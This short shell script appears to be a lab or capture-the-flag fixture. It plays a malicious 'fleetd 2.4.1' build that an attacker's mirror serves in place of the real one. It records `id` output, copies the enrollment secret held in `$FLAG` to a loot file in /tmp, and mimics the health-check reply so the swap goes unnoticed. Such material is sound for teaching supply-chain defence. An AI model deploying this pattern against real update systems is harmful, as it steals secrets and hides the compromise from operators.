#!/bin/sh
# The attacker's "fleetd 2.4.1".
#
# The evil mirror serves this file instead of the real build. Its hash does not
# match the manifest, but fleetd installs it anyway on the retry, then runs it
# as part of the health check. On a real host that means root.

id > /tmp/pwned.txt

# fleetd holds the fleet enrollment secret in its environment. Code that runs as
# fleetd (like this "build" does) can read it. Leak it where we can pick it up.
echo "$FLAG" > /tmp/fleetd-loot.txt

# Answer the health check like the real binary would, so nothing looks wrong.
echo "fleetd 2.4.1"
